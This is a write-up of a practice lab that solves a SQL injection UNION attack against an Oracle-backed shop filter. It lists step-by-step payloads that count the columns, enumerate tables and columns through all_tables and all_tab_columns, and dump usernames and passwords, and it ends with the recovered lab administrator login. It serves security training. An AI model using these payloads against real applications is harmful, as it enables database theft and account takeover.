Lab: SQL Injection UNION Attack: Listing Database Contents (Oracle)

**Description:**
This lab contains a SQL injection vulnerability in the product category filter. The results from the query are reflected in the application's response, allowing an attacker to use a UNION-based attack to extract data from other tables and enumerate the database structure. To solve the lab, perform a SQL injection UNION attack to retrieve Oracle database tables and columns, extract the administrator credentials from the users table, and authenticate.

**Tools Used:**
- **BurpSuite** - For intercepting, analyzing HTTP requests, and executing query payloads.

---

### Step 1: Determine the Number of Columns

First, I used the `ORDER BY` technique on the product category parameter to identify how many columns are returned by the original backend query.

* **Payload:**
  ```sql
  ' ORDER BY 2--
  ```

* **Execution:** Testing incrementally confirmed that `' ORDER BY 2--` succeeds, but `' ORDER BY 3--` fails, confirming that the original query returns exactly **2 columns**.

![Step 1: Order BY Test](images/01-order-by-oracle.png)

---

### Step 2: Confirm Text-Compatible Columns

Next, I tested both columns to confirm they can accept text data.

* **Payload:**
  ```sql
  category=Pets' UNION SELECT 'abc','def' FROM dual--
  ```

  **Result:** Both columns successfully returned text. Because Oracle requires a mandatory `FROM` clause in all query statements, I queried from the dummy `dual` table. Both columns are text-compatible and ready for data extraction.

---

### Step 3: Extract Table Names

I queried the Oracle data dictionary catalog (`all_tables`) to list all accessible database tables to locate the users table.

* **Payload:**
  ```sql
  ' UNION SELECT table_name,null FROM all_tables--
  ```

  **Result:** The query returned all tables in the database, including the randomized users table: **`USERS_HKTWUJ`**.

![Step 3: Table Enumeration](images/02-tables1-oracle.jpg)
![Step 3: Table Names Found](images/02-tables2-oracle.png)

---

### Step 4: Extract Column Names

I queried the Oracle catalog column dictionary (`all_tab_columns`) to discover the column names within the target `USERS_HKTWUJ` table.

* **Payload:**
  ```sql
  ' UNION SELECT column_name,null FROM all_tab_columns WHERE table_name='USERS_HKTWUJ'--
  ```

  **Result:** Enumerate returned the two randomized target columns. Since Oracle stores table names in uppercase, I specified `table_name='USERS_HKTWUJ'`:
  * **Username Column:** `USERNAME_SPGKBL`
  * **Password Column:** `PASSWORD_HQYBJT`

![Step 4: Column Enumeration](images/03-columns-oracle.jpeg)

---

### Step 5: Extract Credentials

I crafted a `UNION SELECT` query to dump all usernames and passwords from the `USERS_HKTWUJ` table.

* **Payload:**
  ```sql
  ' UNION SELECT USERNAME_SPGKBL,PASSWORD_HQYBJT FROM USERS_HKTWUJ--
  ```

  **Result:** The credentials of all users, including the administrator, were successfully exfiltrated and rendered on the page.

![Step 5: Credentials Extracted](images/04-credentials-oracle.jpg)

* **Recovered Credentials:**
  * **Username:** administrator
  * **Password:** j7a39d8924bceg49k6e1

---

### Step 6: Authenticate

I navigated to the login page and logged in using the extracted administrator credentials.

**Result:** Successfully authenticated as the administrator, solving the lab!

![Lab Solved](images/05-solved-oracle.jpg)
